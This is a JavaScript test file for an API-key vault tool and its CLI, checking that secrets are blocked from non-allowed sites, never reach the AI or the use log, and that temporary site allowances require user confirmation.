    const removeSite = await call('allow_hosts', { name: 'API_KEY', remove: ['127.0.0.1'] });
    assert.match(removeSite.text, /may not be sent to any site now/);
    const afterRemove = await call('http_request', { url: `${baseUrl}/echo`, headers: { A: '{{API_KEY}}' } });
    assert.match(afterRemove.text, /BLOCKED/);

    const del = await call('remove_key', { name: 'OTHER_KEY' });
    assert.match(del.text, /^Not deleted/);
    assert.match((await call('list_keys', {})).text, /OTHER_KEY/);
    assert.equal((await call('remove_key', { name: 'NOT_A_KEY' })).isError, true);

    const unknown = await request('tools/call', { name: 'get_secret', arguments: {} });
    assert.ok(unknown.error);

    assert.ok(!everything.includes(SECRET), 'the secret must never appear in anything sent to the AI');
    assert.ok(!everything.includes(Buffer.from(SECRET).toString('base64')));
  } finally {
    child.stdin.end();
    await new Promise((r) => child.on('close', r));
  }
});

test('cli: the use log records each use (tool, site, masked command), never the value', async () => {
  const logFile = path.join(home, 'use-log.jsonl');
  const before = fs.existsSync(logFile) ? fs.readFileSync(logFile, 'utf8').length : 0;
  const r = cli(['run', '--keys', 'API_KEY', '--', process.execPath, '-e', "console.log('ok')"]);
  assert.equal(r.status, 0, r.stderr);
  const added = fs.readFileSync(logFile, 'utf8').slice(before);
  assert.ok(!added.includes(SECRET));
  const row = JSON.parse(added.trim().split('\n').pop());
  assert.equal(row.key, 'API_KEY');
  assert.equal(row.via, 'run');
  assert.match(row.command, /console\.log\('ok'\)/);
  const shown = cli(['log', 'API_KEY', '--limit', '1']);
  assert.match(shown.stdout, /API_KEY {2}run {2}.*console\.log\('ok'\)/);
  assert.equal(JSON.parse(cli(['log', '--json', '--limit', '1']).stdout)[0].key, 'API_KEY');
  // list shows when the value was set.
  assert.match(cli(['list']).stdout, /API_KEY .*\(set today\)/);
});

test('cli: allow --for adds a site for a while only after a yes, and checks the time', () => {
  let r = cli(['allow', 'API_KEY', 'temp.example', '--for', '2h']);
  assert.equal(r.status, 1);
  assert.match(r.stderr, /Cancelled: there is no window or terminal to ask the user in/);
  assert.doesNotMatch(cli(['list']).stdout, /temp\.example/, 'nothing changed without a yes');
  assert.match(cli(['allow', 'API_KEY', 'x.example', '--for', 'soon']).stderr, /--for needs a time like 30m, 2h or 1d/);
  assert.match(cli(['allow', 'API_KEY', 'x.example', '--for', '45d']).stderr, /at most 30 days/);
  assert.match(cli(['allow', 'API_KEY', '--clear', '--for', '1h']).stderr, /cannot be used with --clear/);
});
